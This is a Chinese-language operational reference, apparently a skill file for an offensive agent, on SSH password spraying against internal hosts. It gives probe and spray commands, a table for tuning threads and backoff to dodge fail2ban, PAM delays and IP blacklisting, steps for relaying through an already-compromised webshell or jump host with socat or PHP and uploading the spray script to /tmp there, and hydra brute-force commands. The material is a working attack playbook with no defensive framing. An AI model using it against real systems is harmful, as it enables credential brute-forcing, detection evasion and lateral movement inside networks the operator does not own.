# SSH / 内网跳板喷洒限速探测与参数参考

## 1. 探测轮采样（两轮 `ssh_spray.py` 调用之间决策）

```bash
# 零成本探测：banner/KEX 是否始终可用（不消耗 auth 尝试）
time ssh-keyscan -T 5 -p 22 10.0.0.5 > ./artifacts/target_banner.txt 2>&1
# 耗时采样探测：切 20~30 对计时跑一轮，读完 [SUMMARY] 再决定正式档位
head -n 24 ./artifacts/spray_pairs.txt > ./artifacts/probe_pairs.txt
time python3 "$SKILL_SCRIPT_DIR/scripts/ssh_spray.py" 10.0.0.5 --pairs ./artifacts/probe_pairs.txt --threads 1
```

提取四个手感值：TCP/KEX 耗时、单对密码耗时、`requeued/unanswered` 数、失败计数是否异常增长。基线探测一轮即可，后续每个词表梯度换档时允许再探测一轮。

## 2. 信号 → 诊断 → 调参对照表

| 探测轮观察到的信号 | 判断依据 | 下一轮 `ssh_spray.py` 参数调整 |
| :--- | :--- | :--- |
| `requeued` 集中出现且 `unanswered=0` | `MaxStartups` 满载（10:30:60 默认）或瞬时拒绝，重试能自愈 | `--threads` 降 1（最低 1）；`--backoff 3`~`10`；`--auths-per-conn` 降到 3 |
| 每对密码判定耗时**逐次变慢**（毫秒级→秒级） | PAM `pam_faildelay` / fail2ban 惩罚延迟累积 | **绝不加并发**：保持 `--threads 1`，拆小样本分轮跑；轮间主动 `sleep`（30s~10min） |
| `ssh-keyscan` 拿不到 banner（超时/EOF）且 `unanswered>0` | 源 IP 已被列入黑名单或半开连接堆积 | 停止喷洒！换链路或等待解封后从 `negative` 边界下一对继续，**不要把黑名单期算进已排除** |
| `requeued=0` 且响应稳定在毫秒级 | 目标无防护或阈值远未触顶 | 直连可升 `--threads 2` → `4`；经中继**封顶 2**；`--backoff` 保持默认 |
| `auth_disabled>0`（`password-auth refused`） | sshd 只允许 publickey（或该用户禁密码登录） | 该用户立即停测，剩余密码不计为失败；转找 publickey 泄露/其他入口 |

## 3. 配速纪律与内网中继执行流

- **直连目标**：`--threads` 封顶 **4**；任何 HTTP/PHP/单进程中继：封顶 **2**。
- **升档逐级有测据**：`1 → 2 → 4`，确认 `requeued=0` 再升；**宁慢勿封**，被封 IP 会让后续所有方向全部失效。
- **单连接多密码复用原理**：`ssh_spray.py` 每条 `paramiko.Transport` 连续测同一用户的 5 个密码（`--auths-per-conn 5`，低于 OpenSSH `MaxAuthTries=6`）再重连，TCP/KEX 冲击降低 ~80%；遇到 banner/EOF/超时自动重入队，真正未送达条目单独列在 `UNANSWERED`。
- **经 WebShell / 跳板机探测内网 SSH**：
  - **首选经中继在本机跑 `ssh_spray.py`**：在已控入口起轻量 `socat` / PHP TCP 中继将内网 `TARGET:22` 暴露到可达端口，在本机运行 `python3 "$SKILL_SCRIPT_DIR/scripts/ssh_spray.py" <RELAY_HOST> --port <RELAY_PORT> --pairs ./artifacts/spray_pairs.txt --threads 2`（自带 `--auth-timeout 15` 与 `CIRCUIT_OPEN` 熔断）。**严禁同时在同一入口跳板内起高并发 `curl_multi`/`hydra` 洪泛**。
  - **无直连端口时传进跳板跑**：把 `ssh_spray.py` 与 `spray_pairs.txt` 上传到跳板 `/tmp/` 后用 `--threads 1~2` 执行；仅 `sshpass`/`ftp` 可用时并发 `<= 2`，超时/断连绝不计为密码错误。
- **hydra 备选（仅限目标稳定、直连允许并发时）**：
  ```bash
  hydra -C ./artifacts/spray_pairs.txt -t 8 -f ssh://TARGET:22
  hydra -L ./users.txt -P /usr/share/wordlists/passwords/pwdb-top1k.txt -t 8 -f ssh://TARGET:22
  ```
